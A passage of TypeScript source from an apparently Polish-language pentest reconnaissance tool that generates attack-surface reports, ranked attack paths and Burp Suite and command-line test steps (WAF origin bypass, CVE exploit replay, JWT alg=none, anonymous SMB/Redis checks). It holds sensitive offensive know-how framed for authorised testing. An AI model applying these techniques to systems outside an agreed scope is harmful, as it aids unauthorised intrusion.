  if (f.waf || f.edgeProvider) add(36, "Obejście WAF/CDN i dostęp do originu", [f.waf && `WAF: ${f.waf}`, f.edgeProvider && `edge: ${f.edgeProvider}`].filter(Boolean).join(" · "), "Bezpośredni origin może nie mieć reguł WAF; historia DNS/certyfikatów/subdomen często ujawnia adres IP originu.", "dig +short A <subdomeny> · crt.sh · SecurityTrails/URLScan (historia) · curl --resolve <host>:443:<ip-origin> https://<host>/", "Repeater: porównaj odpowiedzi dla Host/X-Forwarded-Host i bezpośredniego IP; testuj cache poisoning i routing; nie fuzzuj agresywnie.", "różnica odpowiedzi/statusu między CDN a originem lub potwierdzenie braku filtrów na originie");
  if (dmarcPolicyWeak(f) || spfPolicyPermissive(f.spfPolicy)) add(38, "Spoofing poczty (SPF/DMARC)", `SPF: ${f.spfPolicy || "brak"} · DMARC: ${f.dmarcPolicy || "brak"}`, "Brak egzekwowania DMARC lub permisywny SPF pozwala wysyłać wiadomości podszywające się pod domenę — ryzyko phishingu wobec klientów/pracowników.", `dig +short TXT ${f.hostname || host} · dig +short TXT _dmarc.${f.hostname || host}`, "Burp nie testuje poczty — użyj Collaboratora/reguł poczty tylko w RoE; udokumentuj rekordy TXT jako dowód konfiguracji.", "rekordy SPF/DMARC + wynik analizy (bez wysyłki phishingu poza RoE)");
  if ((f.discoveredSubdomains?.length || 0) + (f.waybackUrls?.length || 0) + (f.urlscanScans || 0) > 0) add(46, "Historyczne hosty, URL-e i skany", [f.discoveredSubdomains?.length ? `${f.discoveredSubdomains.length} subdomen` : "", f.waybackUrls?.length ? `${f.waybackUrls.length} URL-i Wayback` : "", f.urlscanScans !== undefined ? `${f.urlscanScans} skanów URLScan` : "", f.entryPoints?.length ? `${f.entryPoints.length} punktów wejścia` : ""].filter(Boolean).join(" · "), "Zapomniane panele, staging, backupy i stare endpointy często nie mają aktualnych zabezpieczeń i ujawniają dane lub podatne wersje.", `waybackurls ${f.baseDomain || host} | head · dig +short CNAME <subdomena> · curl -skIL https://<host>/`, "Site map: dodaj hosty/URL-e w scope, przejrzyj odpowiedzi 200/401/403, oznacz kolorem; Repeater dla starych endpointów.", "lista aktywnych historycznych ścieżek/hostów z kodem odpowiedzi i dowodem, że należą do celu");
  if ((f.certExpired || 0) > 0) add(52, "Wygasłe certyfikaty / problemy TLS", `${f.certExpired} wygasłych certyfikatów w CT`, "Wygasły lub źle skonfigurowany TLS może powodować ostrzeżenia i obniżać zaufanie; stare certyfikaty ujawniają historyczne hosty.", `testssl.sh --full ${host}:443 · openssl s_client -connect ${host}:443 -servername ${host} </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName`, "użyj Repeatera do sprawdzenia, czy HSTS i nagłówki są spójne na HTTP/HTTPS i subdomenach; nie wymuszaj downgrade poza RoE.", "wynik testssl/openssl z datami + lista SAN-ów i porównanie z DNS/CT");
  if (!paths.length) add(20, "Punkt wyjścia pentestera (baseline) — brak wyraźnych sygnałów w danych pasywnych", "Źródła nie zwróciły podatności, portów ani technologii (lub host jest silnie filtrowany)", "Brak danych nie oznacza bezpieczeństwa — celem jest zbudowanie własnej mapy aplikacji i wersji.", `nmap -sV -Pn -p 80,443,22,3389 ${host} · whatweb https://${host}/ · curl -skI https://${host}/ · dig +short A/AAAA/MX/TXT/NS ${f.baseDomain || host}`, "Burp: Target → Scope → Add, Proxy → HTTP history, przejdź stronę ręcznie; Site map → crawl; Repeater na każdy parametr.", "banner/wersja, nagłówki, mapa endpointów i formularzy, certyfikat TLS");
  paths.sort((a, b) => b.score - a.score);
  return paths.slice(0, 10).map((p, i) => `${i + 1}. ${p.html}`).join("<br><br>");
}
/** Burp Suite dopasowany do wiedzy o celu: co można zrobić, czym i jaki dowód zebrać. */
function burpWhatCanIDo(f: Facts): string {
  const host = f.hostname || f.ip || "<cel>";
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""}`.toLowerCase();
  const has = (re: RegExp) => re.test(stack);
  const lines: string[] = [];
  const add = (goal: string, tool: string, result: string, proof: string) => lines.push(`• ${goal} → ${tool} → ${result} → dowód: ${proof}`);
  const firstEp = (f.pageInfo?.endpoints || []).find(e => /^\//.test(e)) || (f.pageInfo?.endpoints || [])[0] || "";
  const epPath = firstEp ? (firstEp.startsWith("/") ? firstEp : `/${firstEp}`) : "";
  lines.push(`• Konkret dla celu ${host}: ustaw Target → Scope → Add na ${f.httpFinalUrl || `https://${host}/`}, włącz Proxy → Intercept tylko na czas nauki, potem pracuj w HTTP history i Repeaterze.${epPath ? ` Pierwszy realny endpoint z JS do sprawdzenia autoryzacji: ${epPath} (w Repeaterze: zmień metodę na OPTIONS, potem GET z tokenem konta A i B).` : ""}${f.openPorts?.length ? ` Porty do korelacji z requestami HTTP: ${f.openPorts.filter(p => [80, 443, 8080, 8443, 8000, 8888, 3000, 9090, 9200, 2375].includes(p)).join(", ") || f.openPorts.slice(0, 8).join(", ")}.` : ""}`);
  add("Zmapuj cały cel i zapisz ruch", "Proxy → Scope (dodaj hosty z CT/subdomen/URLScan) + HTTP history + Site map (kolorowanie)", "pełna lista żądań, parametrów, plików JS i odpowiedzi widocznych w przeglądarce", "Site map z hostami w scope, eksport HTTP history");
  if ((f.cveDetails || []).length || Object.values(f.versionExploits || {}).some(v => v.length)) add("Odtwórz exploit CVE dopasowany do wykrytej wersji", "Repeater 1:1 z payloadem z sekcji Podatności + Decoder/Hackvertor do kodowania; ruch msfconsole przez proxy", "potwierdzenie podatności na dokładnie tej wersji bez ślepego fuzzingu", "żądanie + odpowiedź z Repeatera, banner wersji, wynik check MSF/nuclei");
  if ((f.pageInfo?.endpoints?.length || 0) > 0 || (f.pageInfo?.forms || 0) > 0) add("Sprawdź autoryzację obiektową (IDOR/BOLA) i wymuszenie uprawnień", "BApp Autorize (sesja A z tokenem B) + Repeater + Comparer", "dostęp do cudzych danych lub akcji mimo braku uprawnień", "odpowiedź z danymi obiektu B dla sesji A + porównanie rozmiaru/statusu");
  if ((f.pageInfo?.endpoints?.length || 0) > 0 || (f.httpMethods || []).includes("OPTIONS")) add("Znajdź ukryte parametry, nagłówki i metody", "BApp Param Miner + Repeater (OPTIONS) + Turbo Intruder z małą listą", "nowe parametry wejścia, nagłówki debug, metody zapisu", "lista odkrytych parametrów/nagłówków + żądanie/odpowiedź");
  if (f.pageInfo?.forms || f.openAdminPanels?.length || f.cookieIssues?.length) add("Przeanalizuj logowanie, sesję i tokeny", "Intercept + Repeater + Sequencer + BApp JWT Editor (jeśli JWT/OAuth)", "obejście MFA/autoryzacji, słaby token, brak rotacji sesji, alg=none oraz mylenie algorytmów (key confusion)", "para tokenów/cookies, zaakceptowany zmodyfikowany token, wynik entropii Sequencera");
  if ((f.technologies || []).some(t => /graphql/i.test(t.name)) || (f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e))) add("Zbadaj GraphQL", "BApp InQL + Repeater", "pełny schemat, mutacje, autoryzacja per pole, batching/depth", "zrzut schematu + odpowiedź z danymi innego użytkownika");
  if (f.htmlSecrets?.length || f.pageInfo?.sourceMaps?.length) add("Poszukaj sekretów i endpointów w JS/source mapach", "HTTP history + Logger++ (filtr), Site map → pobierz .map, Decoder", "klucze API, tokeny, wewnętrzne URL-e, komentarze deweloperskie", "zredagowany sekret + lista plików/URL-i + plan rotacji");
  if (has(/wordpress|woocommerce/) || f.wpChecks?.length) add("Testuj WordPress", "WPScan + Repeater/Intruder", "wersje wtyczek/motywów, użytkownicy, podatne endpointy REST/XML-RPC", "wynik WPScan + lista użytkowników/wersji + żądanie z Repeatera");
  if (has(/java|spring|tomcat|struts|log4j/) || has(/php|laravel|symfony/) || has(/asp\.?net|iis/) || has(/node|express|next/)) add("Testuj pod wykryty stack (wstrzyknięcia/deserializacja/RCE)", "Collaborator Everywhere + Hackvertor + BApps: Java Deserialization Scanner (Java), Backslash Powered Scanner (PHP), ViewState/ASP.NET, JSON/NoSQL (Node)", "blind SSRF/XXE/RCE z callbackiem lub wykonanie kodu/odczyt pliku", "callback DNS/HTTP Collaboratora lub marker w odpowiedzi + komenda/żądanie");
  if ((f.technologies || []).some(t => /react|angular|vue|svelte/i.test(t.name)) || f.pageInfo?.sourceMaps?.length) add("Testuj frontend/DOM XSS", "DOM Invader (wbudowany w Burp) + Repeater", "źródła i ujścia DOM XSS, otwarte przekierowania, postMessage", "marker wykonany w DOM + nagranie/żądanie");
  if (f.waf || f.edgeProvider || f.httpRedirects?.length) add("Sprawdź routing, Host header i cache", "Repeater (Host/X-Forwarded-Host) + Comparer + Turbo Intruder", "cache poisoning, obejście WAF, dostęp do originu, otwarte przekierowanie", "porównanie odpowiedzi dla różnych Host/Origin + status/Location");
  add("Zbierz dowody i przygotuj raport", "Logger++ (filtry statusów/rozmiarów), Save items, kopiuj jako curl, oznaczanie kolorami", "spójny, powtarzalny materiał dowodowy dla każdego ustalenia", "żądanie + odpowiedź + czas + konto testowe + komenda terminala");
  return lines.join("\n");
}
function buildAttackSurface(f: Facts): Card | null {
  const rows: Row[] = [];
  const add = (k: string, v: unknown, html = false) => { if (v === undefined || v === null || v === "") return; rows.push({ k, v: String(v), html }); };
  add("Cel", [f.hostname, f.ip].filter(Boolean).join(" / "));
  if (f.surfaceScore !== undefined) {
    const g = surfaceGradeOf(f.surfaceScore);
    add("Powierzchnia ataku", `Ocena ${f.surfaceGrade || g.grade} — ${g.label} · ${f.surfaceScore}/100\nBrane pod uwagę: takeover, AXFR, KEV/CVE, ryzykowne porty, nagłówki, DNSBL, CORS, ujawnienia w nagłówkach.`);
  }
  add("📡 Pokrycie darmowych źródeł (bez kluczy API) — co zwróciło dane w tym skanie", freeSourceCoverageLines(f));
  add("🧠 Brief operacyjny — co wiemy o celu i od czego zacząć (dla pentestera)", attackSurfaceBrief(f));
  add("🛣️ Najbardziej obiecujące ścieżki ataku (dane → hipoteza → narzędzie → Burp → dowód)", attackPathsHtml(f), true);
  add("📖 Jak czytać tę kartę — przewodnik pentestera", "Czytaj od góry: ocena powierzchni, szybki przegląd i podsumowanie wykonawcze mówią, jak bardzo cel wystawia się na atak; inwentarz i dowody to twarde fakty pasywnego rekonesansu (hipotezy, nie dowód podatności). 🧰 Arsenał i ⌨️ Komendy terminalowe to konkretne narzędzia i komendy do potwierdzenia ustaleń na żywo, sekcja 🧪 Burp Suite prowadzi testy webowe krok po kroku, a 🎯 Kolejność działań układa pracę od największego wpływu (najpierw własność DNS/usługi i znane exploity z PoC, potem ekspozycja usług, na końcu fuzzing webowy). Dowód to zapisana odpowiedź narzędzia (banner, check, Repeater) z komendą i czasem wykonania — wszystko wyłącznie w uzgodnionym zakresie (RoE).");
  if (f.surfaceScore !== undefined && f.surfaceScore > 0) {
    const pts: Array<[string, number]> = [];
    const confN = (f.takeoverDetails || []).filter(d => d.state === "confirmed").length;
    const dangN = (f.takeoverDetails || []).filter(d => d.state === "dangling").length;
    const takeoverPts = Math.min(40, confN * 20 + dangN * 8);
    if (takeoverPts) pts.push(["takeover/dangling CNAME", takeoverPts]);
    if (f.zoneTransfer?.length) pts.push(["AXFR", 14]);
    const kevPts = Math.min(20, (f.kevCves?.length || 0) * 6);
    if (kevPts) pts.push(["CISA KEV", kevPts]);
    const critP = (f.portDetails || []).filter(p9 => portInfo(p9.port).risk === "critical").length;
    const highP = (f.portDetails || []).filter(p9 => portInfo(p9.port).risk === "high").length;
    const portPts = Math.min(20, critP * 6 + highP * 2);
    if (portPts) pts.push(["ryzykowne porty", portPts]);
    if (f.securityScore !== undefined && f.securityScore < 75) pts.push(["nagłówki bezpieczeństwa", Math.round((75 - f.securityScore) / 3)]);
    if (f.dnsblScore) pts.push(["DNSBL/reputacja", Math.round(f.dnsblScore / 5)]);
    if (f.openAdminPanels?.length) pts.push(["panele admin", 8]);
    const corsPts = Math.min(10, (f.corsIssues?.length || 0) * 4);
    if (corsPts) pts.push(["CORS", corsPts]);
    if (f.htmlSecrets?.length) pts.push(["sekrety w HTML", Math.min(16, 6 + f.htmlSecrets.length * 2)]);
    const eolPts = Math.min(12, (f.eolStatus || []).filter(e => !e.supported).length * 5);
    if (eolPts) pts.push(["wersje po EOL", eolPts]);
    const wpPts = Math.min(10, (f.wpChecks || []).filter(c => c.outdated).length * 4);
    if (wpPts) pts.push(["nieaktualny WordPress", wpPts]);
    if (pts.length) add("🧮 Składowe oceny powierzchni ataku (punkty)", pts.sort((a, b) => b[1] - a[1]).map(([label, v]) => `${label}: +${v}`).join(" · ") + `\nSuma głównych składowych vs ocena całkowita: ${f.surfaceScore}/100 (drobne składowe DNS/BGP/subdomen mogą doliczać resztę).`);
  }
  {
    const confirmedT = (f.takeoverDetails || []).filter(d => d.state === "confirmed").length;
    const danglingT = (f.takeoverDetails || []).filter(d => d.state === "dangling").length;
    const critPorts = (f.portDetails || []).filter(p2 => portInfo(p2.port).risk === "critical").length;
    const highPortsN = (f.portDetails || []).filter(p2 => portInfo(p2.port).risk === "high").length;
    const eolN = (f.eolStatus || []).filter(e => !e.supported).length;
    const wpStale = (f.wpChecks || []).filter(c => c.outdated).length;
    const vectors: string[] = [];
    if (confirmedT) vectors.push(`potwierdzony subdomain takeover (${confirmedT})`);
    else if (danglingT) vectors.push(`kandydaci na takeover/dangling CNAME (${danglingT})`);
    if (f.zoneTransfer?.length) vectors.push("otwarty AXFR (pełna strefa DNS)");
    if (f.kevCves?.length) vectors.push(`${f.kevCves.length}× CISA KEV`);
    else if ((f.cveDetails || []).some(c => (c.cvss || 0) >= 9)) vectors.push("CVE o ocenie krytycznej (CVSS ≥ 9)");
    else if (f.cves?.length) vectors.push(`${f.cves.length} CVE`);
    if (critPorts) vectors.push(`${critPorts} usług o ryzyku krytycznym`);
    else if (highPortsN) vectors.push(`${highPortsN} usług o ryzyku wysokim`);
    if (f.openAdminPanels?.length) vectors.push(`${f.openAdminPanels.length} publicznych paneli admin`);
    if (f.htmlSecrets?.length) vectors.push(`${f.htmlSecrets.length} potencjalnych sekretów w HTML`);
    if (eolN) vectors.push(`${eolN} wersji po EOL`);
    if (wpStale) vectors.push(`${wpStale} nieaktualnych komponentów WP`);
    if (f.otxMalwareCount) vectors.push(`${f.otxMalwareCount} próbek malware powiązanych w OTX`);
    else if (f.otxPulses) vectors.push(`${f.otxPulses} pulsów OTX z kontekstem zagrożenia`);
    if (f.dnsblListed?.length) vectors.push(`wpisy DNSBL (${f.dnsblListed.length})`);
    const target = [f.hostname, f.ip].filter(Boolean).join(" / ") || "cel";
    const summary = `Cel ${target} jest wystawiony publicznie i ma powierzchnię ataku ${f.surfaceGrade || surfaceGradeOf(f.surfaceScore || 0).grade} (${f.surfaceScore ?? "?"}/100). `
      + (vectors.length ? `Główne wektory wejścia wg danych pasywnych: ${vectors.join("; ")}. ` : "Z danych pasywnych nie wynika krytyczny wektor wejścia — utrzymaj monitoring i okresowy rescanning. ")
      + `Kolejność pracy pentestera: najpierw własność DNS/usługi (takeover, AXFR), potem znane podatności z dostępnym PoC (KEV/CVE + wersje), dalej ekspozycja usług i paneli, na końcu wektory aplikacyjne (formularze, endpointy, CORS/cookies). Szczegóły i komendy: sekcje poniżej oraz karta Priorytety.`;
    add("📋 Podsumowanie wykonawcze", summary);
    {
      const chips: string[] = [];
      const scoreCls = (f.surfaceScore || 0) >= 80 ? "critical" : (f.surfaceScore || 0) >= 60 ? "high" : (f.surfaceScore || 0) >= 40 ? "medium" : "info";
      if (f.surfaceScore !== undefined) chips.push(`<span class="badge ${scoreCls}">ocena ${esc(f.surfaceGrade || surfaceGradeOf(f.surfaceScore).grade)} · ${f.surfaceScore}/100</span>`);
      if (f.kevCves?.length) chips.push(`<span class="badge critical">KEV: ${f.kevCves.length}</span>`);
      if (confirmedT) chips.push(`<span class="badge critical">takeover: ${confirmedT}</span>`);
      else if (danglingT) chips.push(`<span class="badge high">dangling CNAME: ${danglingT}</span>`);
      if (critPorts) chips.push(`<span class="badge critical">porty krytyczne: ${critPorts}</span>`);
      if (f.openAdminPanels?.length) chips.push(`<span class="badge high">panele admin: ${f.openAdminPanels.length}</span>`);
      if (f.htmlSecrets?.length) chips.push(`<span class="badge high">sekrety w HTML: ${f.htmlSecrets.length}</span>`);
      if (eolN) chips.push(`<span class="badge medium">EOL: ${eolN}</span>`);
      if (f.dnsblListed?.length) chips.push(`<span class="badge medium">DNSBL: ${f.dnsblListed.length}</span>`);
      if (chips.length > 1) add("📊 Szybki przegląd celu", chips.join(" "), true);
    }
    const inv: string[] = [];
    inv.push(`Host/IP/PTR: ${[f.hostname, f.ip, f.ptr].filter(Boolean).join(" · ") || "—"}`);
    if (f.webUrls?.length) inv.push(`Adresy web (porty): ${f.webUrls.slice(0, 10).join(", ")}`);
    if ((f.openPorts || []).length) inv.push(`Otwarte porty wg pasywnych źródeł: ${f.openPorts!.join(", ")}`);
    if (f.entryPoints?.length) inv.push(`Punkty wejścia (subdomeny/hosty): ${f.entryPoints.length}${f.entryPoints.length ? ` — ${f.entryPoints.slice(0, 12).join(", ")}` : ""}`);
    if (f.discoveredSubdomains?.length) inv.push(`Subdomeny z CT/OSINT: ${f.discoveredSubdomains.length}`);
    if (f.hostnames?.length) inv.push(`Hosty na IP: ${f.hostnames.slice(0, 20).join(", ")}`);
    if (f.httpFinalUrl) inv.push(`Final URL aplikacji: ${f.httpFinalUrl}`);
    if (f.rdapHandle || f.rdapName || f.rdapType) inv.push(`RDAP: ${[f.rdapHandle, f.rdapName, f.rdapType].filter(Boolean).join(" · ")}`);
    if (f.ipRangeStart || f.ipRangeEnd) inv.push(`Zakres IP: ${[f.ipRangeStart, f.ipRangeEnd].filter(Boolean).join(" – ")}`);
    if (f.usageType || f.timezone || f.continent || f.postal) inv.push(`Kontekst IP: ${[f.usageType, f.timezone, f.continent, f.postal && `kod pocztowy ${f.postal}`, f.countryCode].filter(Boolean).join(" · ")}`);
    if (f.subdomainCount !== undefined) inv.push(`Subdomeny (realne/aktywne wg źródeł): ${f.subdomainCount}`);
    if (f.org && f.org !== f.asnName) inv.push(`Organizacja (RDAP/geo): ${f.org}`);
    if (f.peeringName) inv.push(`PeeringDB: ${f.peeringName}${f.peeringIx !== undefined ? ` · ${f.peeringIx} IX` : ""}${f.peeringFac !== undefined ? ` · ${f.peeringFac} facility` : ""}`);
    if (f.shodanTags?.length) inv.push(`Shodan tagi: ${f.shodanTags.slice(0, 15).join(", ")}`);
    if (f.shodanRisks?.length) inv.push(`Shodan ryzyka: ${f.shodanRisks.slice(0, 10).join(", ")}`);
    if (f.shodanTagDetails?.length) inv.push(`Shodan szczegóły tagów: ${f.shodanTagDetails.slice(0, 8).join(" · ")}`);
    if (f.reverseIpCount !== undefined) inv.push(`Domen na współdzielonym IP: ${f.reverseIpCount}${f.hostnames?.length ? ` (${f.hostnames.slice(0, 10).join(", ")}${f.hostnames.length > 10 ? " …" : ""})` : ""}`);
    if (f.domainRegistrar || f.domainCreated || f.domainExpires) inv.push(`Domena (rejestracja): ${[f.domainRegistrar && `rejestrator ${f.domainRegistrar}`, f.domainCreated && `utworzona ${f.domainCreated}${f.domainAgeDays !== undefined ? ` (${f.domainAgeDays} dni)` : ""}`, f.domainExpires && `wygasa ${f.domainExpires}${f.domainExpiryDays !== undefined ? ` (za ${f.domainExpiryDays} dni)` : ""}`].filter(Boolean).join(" · ")}`);
    if (f.isp && f.isp !== f.asnName && f.isp !== f.org) inv.push(`ISP / dostęp: ${f.isp}`);
    if (f.allocation || f.allocationName) inv.push(`Alokacja RIR: ${[f.allocation, f.allocationName].filter(Boolean).join(" · ")}${f.rir ? ` · ${f.rir}` : ""}`);
    if (f.abuse?.length || f.riskScore !== undefined || f.risk?.length) inv.push(`Reputacja/abuse (RDAP): ${[f.abuse?.length ? `abuse ${f.abuse.slice(0, 3).join(", ")}` : "", f.riskScore !== undefined ? `risk score ${f.riskScore}` : "", f.risk?.length ? `flagi: ${f.risk.slice(0, 5).join(", ")}` : ""].filter(Boolean).join(" · ")}`);
    if (f.baseDomain && f.baseDomain !== f.hostname) inv.push(`Domena bazowa: ${f.baseDomain}`);
    if (inv.length > 1) add("🗂️ Inwentarz celu (hosty i usługi)", inv.join("\n"));
    if (f.scanDelta) add("🔄 Zmiany od poprzedniego skanu (porównanie lokalne)", f.scanDelta);
    {
      const interp: string[] = [];
      if (confirmedT) interp.push("Potwierdzone przejęcie subdomeny = atakujący może podstawić treść pod zaufaną domeną (phishing, zaufanie cookies) — odzyskaj zasób hostingowy albo usuń rekord DNS natychmiast.");
      else if (danglingT) interp.push("Porzucone CNAME/delegacje NS to zaproszenie do przejęcia: jeśli usługa hostingowa zwolniła nazwę, przejmie ją pierwszy lepszy — usuń osierocone rekordy albo przywróć usługi.");
      if (f.zoneTransfer?.length) interp.push("Otwarty AXFR oddaje atakującemu pełną mapę strefy (hosty dev/wewnętrzne, rekordy SRV/TXT) za darmo — ogranicz transfery strefy do zaufanych serwerów secondary.");
      if (f.kevCves?.length) interp.push(`Wpisy CISA KEV (${f.kevCves.length}) to podatności aktywnie wykorzystywane w internecie — traktuj je jak otwarte drzwi: najpierw potwierdzenie wersji, potem check/PoC z sekcji podatności.`);
      else if ((f.cveDetails || []).some(c => (c.cvss || 0) >= 9)) interp.push("CVE o ocenie krytycznej z PoC poniżej: najpierw potwierdzenie wersji bannera/pliku, potem check w MSF albo jedno żądanie w Burp Repeaterze — nie od razu exploit.");
      if (critPorts) interp.push("Usługi o krytycznym ryzyku wystawione publicznie to bezpośrednia powierzchnia logowań i znanych exploitów — VPN/IP allowlist i uwierzytelnianie w pierwszej kolejności.");
      if (f.openAdminPanels?.length) interp.push("Publiczne panele administracyjne to cel nr 1 dla credential stuffing — MFA, IP allowlist/VPN i silne hasła przed kolejnymi testami.");
      if (f.htmlSecrets?.length) interp.push("Sekret/token w HTML jest widoczny dla każdego gościa (często klucz do API) — zweryfikuj charakter wartości i rotuj prawdziwe klucze; nie używaj cudzego sekretu do testów.");
      if (eolN) interp.push("Wersje po EOL nie otrzymują poprawek bezpieczeństwa — nawet drobny błąd w takim komponencie zostaje otwarty na zawsze; zaplanuj migrację i ogranicz ekspozycję.");
      if (wpStale) interp.push("Nieaktualne wtyczki/motywy WordPress to najczęstszy wektor wejścia do stron WP — aktualizacje i CVE per komponent (WPScan) przed fuzzingiem.");
      if (f.dnsblListed?.length) interp.push("Wpisy DNSBL zwykle oznaczają wcześniejsze nadużycia (spam, kompromitacja, otwarte proxy) — skoreluj z logami poczty i serwera, zanim wnioskujesz o delistę.");
      if (f.otxMalwareCount) interp.push("Powiązania malware w OTX mogą oznaczać zainfekowany host albo współdzielone IP hostingowe — sprawdź procesy i ruch wychodzący, zanim nazwiesz to infekcją.");
      if (f.corsIssues?.length || f.cookieIssues?.length) interp.push("CORS i flagi cookies same w sobie rzadko są wejściem, ale ułatwiają kradzież sesji i XSS — testuj je w Burpie dopiero po wektorach z PoC.");
      if (interp.length) add("🧭 Interpretacja pentesterska (co to oznacza w praktyce)", interp.slice(0, 6).map(line => `• ${line}`).join("\n"));
    }
  }

  const infra: string[] = [];
  if (f.asn) infra.push(`ASN: AS${asnNumber(f.asn)}${f.asnName ? ` · ${f.asnName}` : ""}`);
  if (f.org && f.org !== f.asnName) infra.push(`Organizacja: ${f.org}`);
  if (f.prefix || f.networkCidr) infra.push(`Prefix: ${f.prefix || f.networkCidr}`);
  if (f.rir) infra.push(`RIR: ${f.rir}`);
  if (f.country || f.city || f.postal) infra.push(`Lokalizacja: ${[f.city, f.region, f.postal && `kod ${f.postal}`, f.country, f.countryCode && `(${f.countryCode})`].filter(Boolean).join(", ")}`);
  const netType = detectNetworkType(f), cloud = detectCloudProvider(f);
  if (netType) infra.push(`Typ sieci: ${netType}`);
  if (cloud) infra.push(`Cloud: ${cloud}`);
  if (f.reverseIpCount !== undefined) infra.push(`Domeny na IP: ${f.reverseIpCount}`);
  if (f.peeringIx !== undefined || f.peeringFac !== undefined) infra.push(`PeeringDB: ${f.peeringIx ?? 0} IX · ${f.peeringFac ?? 0} facility`);
  add("Infrastruktura", infra.join("\n"));

  if (f.portDetails?.length || f.openPorts?.length) {
    const details: PortSvc[] = f.portDetails?.length
      ? f.portDetails
      : (f.openPorts || []).map(port => ({ port, service: PORT_SERVICES[port] || "nieznana" }));
    const grouped = new Map<string, string[]>();
    for (const p of details) {
      const info = portInfo(p.port);
      const risk = info.risk === "info" ? "" : ` · ryzyko: ${PORT_RISK_LABEL[info.risk]}`;
      const product = p.product ? ` · ${p.product}${p.version ? ` ${p.version}` : ""}` : "";
      const line = `${p.port}/tcp · ${p.service || info.service}${product}${risk}${info.note ? `\n  ${info.note}` : ""}`;
      if (!grouped.has(info.category)) grouped.set(info.category, []);
      grouped.get(info.category)!.push(line);
    }
    add("Porty / usługi (wg kategorii)", Array.from(grouped.entries()).map(([category, lines]) => `[${category}]\n${lines.join("\n")}`).join("\n\n"));
    {
      const checkTips: Array<[RegExp, string]> = [
        [/web|aplikacj/i, "web/aplikacje: potwierdź banner i wersję (nmap -sV, whatweb), metody HTTP i nagłówki; vhosty testuj osobno nagłówkiem Host."],
        [/zdalny|remote/i, "zdalny dostęp (SSH/RDP/VNC): sprawdź metody logowania, MFA i politykę haseł; próbę logowania wykonuj tylko kontami testowymi w RoE."],
        [/baz|cache|danych/i, "bazy/cache: czy wymagają uwierzytelnienia (banner + połączenie własnym kontem testowym); anonimowy dostęp = krytyczna ekspozycja, zgłoś od razu."],
        [/docker|kubernetes|devops|orkiestrac/i, "DevOps/kontenery: sprawdź anonimowy dostęp do API (bezpieczne GET wersji/list) — odczyt bez logowania to wyciek informacji o infrastrukturze."],
        [/windows|active directory|samba|smb/i, "Windows/SMB: listowanie udziałów bez logowania (smbclient -N) i podpisywanie SMB; enumerację użytkowników ogranicz do odczytu."],
        [/poczta|mail|smtp|imap|pop/i, "poczta: banner, STARTTLS, SPF/DKIM/DMARC (karta poczty) oraz czy serwer nie jest otwartym relay (test tylko w RoE)."],
        [/dns|infrastrukt/i, "DNS/infrastruktura: wersja, recursion i AXFR (dig) — szczegóły w sekcji DNS/subdomeny/TLS."],
        [/monitor|zarządz|management/i, "monitoring/zarządzanie: czy panele wymagają logowania; anonimowe metryki (np. /metrics) traktuj jako wyciek informacji."],
        [/vpn|proxy/i, "VPN/proxy: wersja serwisu i metody tunelowania; sprawdź, czy proxy nie jest otwarte dla internetu."],
      ];
      const tips = checkTips.filter(([re]) => [...grouped.keys()].some(k => re.test(k))).map(([, txt]) => `• ${txt}`);
      const portTips: Record<number, string> = {
        22: "SSH(22): ssh-audit <host> — algorytmy i host key; logowanie tylko kontami testowymi.",
        443: "HTTPS(443): testssl.sh <host>:443 — protokoły, szyfry i ważność certyfikatu vs SAN-y z sekcji DNS.",
        8443: "8443: zwykle panel/zarządzanie HTTPS — sprawdź nagłówki logowania i czy nie wymaga VPN/allowlisty.",
        9200: "Elasticsearch(9200): GET / bez logowania = otwarta baza do odczytu/zmiany — zgłoś jako krytyczne, nie pobieraj danych.",
        2375: "Docker API(2375): GET /version bez logowania = droga do przejęcia hosta przez API kontenerów — natychmiastowa eskalacja.",
        3306: "MySQL(3306): nie testuj haseł — sprawdź banner i czy port wymaga uwierzytelnienia (połączenie własnym kontem testowym).",
        5432: "PostgreSQL(5432): uwierzytelnianie i TLS; brak uwierzytelnienia przy dostępie sieciowym = krytyczna ekspozycja. Wersję z bannera (nmap -sV) porównaj z progami poprawek CVE z sekcji Podatności.",
        6379: "Redis(6379): PING bez hasła = pełny dostęp do danych — zgłoś od razu (redis-cli -h <host> ping).",
        27017: "MongoDB(27017): brak uwierzytelnienia = odczyt/zapis bazy — zgłoś od razu, nie pobieraj kolekcji.",
        445: "SMB(445): smbclient -L //host -N — anonimowe udziały; podpis SMB w ustawieniach usługi.",
        3389: "RDP(3389): NLA i wersja z nmap -sV; MFA/VPN zamiast publicznej ekspozycji.",
        5900: "VNC(5900): czy wymaga hasła (banner) — publiczny VNC traktuj jak otwartą konsolę.",
        111: "RPCbind(111): rpcinfo -p — usługi RPC nie powinny być wystawione na zewnątrz.",
        161: "SNMP(161): odczyt sysDescr jako dowód wersji; community strings testuj tylko w RoE/labie.",
        1433: "MSSQL(1433): nmap -sV (wersja) + czy wymaga uwierzytelnienia Windows/SQL; publiczny MSSQL bez uwierzytelnienia to krytyczna ekspozycja.",
        1521: "Oracle(1521): banner listenera z wersją; ogranicz do sieci aplikacji/VPN.",
        5984: "CouchDB(5984): GET / bez logowania pokazuje wersję i nazwę bazy — odczyt bez uwierzytelnienia = krytyczna ekspozycja.",
        9042: "Cassandra(9042): banner protokołu binarnego z wersją; wymaga uwierzytelnienia, port powinien być dostępny tylko z sieci aplikacji.",
        8086: "InfluxDB(8086): GET /ping bez uwierzytelnienia pokazuje wersję; API zapisu bez tokena = krytyczna ekspozycja.",
        53: "DNS(53): recursion/AXFR — szczegóły w sekcji DNS/subdomeny/TLS.",
      };
      for (const [portStr, txt] of Object.entries(portTips)) { const pn = Number(portStr); if (details.some(p9 => p9.port === pn)) tips.push(`• ${pn}: ${txt}`); }
      if (tips.length) tips.unshift("Kolejność: najpierw porty krytyczne/wysokie (komendy w sekcji Komendy weryfikacji portów), potem pozostałe usługi; dla każdego portu zapisz banner i wersję z nmap -sV/whatweb jako dowód.");
      {
        const dbVers = (f.portDetails || []).filter(p9 => p9.version && /postgres|mysql|maria|mongo|redis|elastic/i.test(`${p9.product || ""} ${p9.service || ""}`)).map(p9 => `${p9.port}: ${p9.product || p9.service} ${p9.version}`);
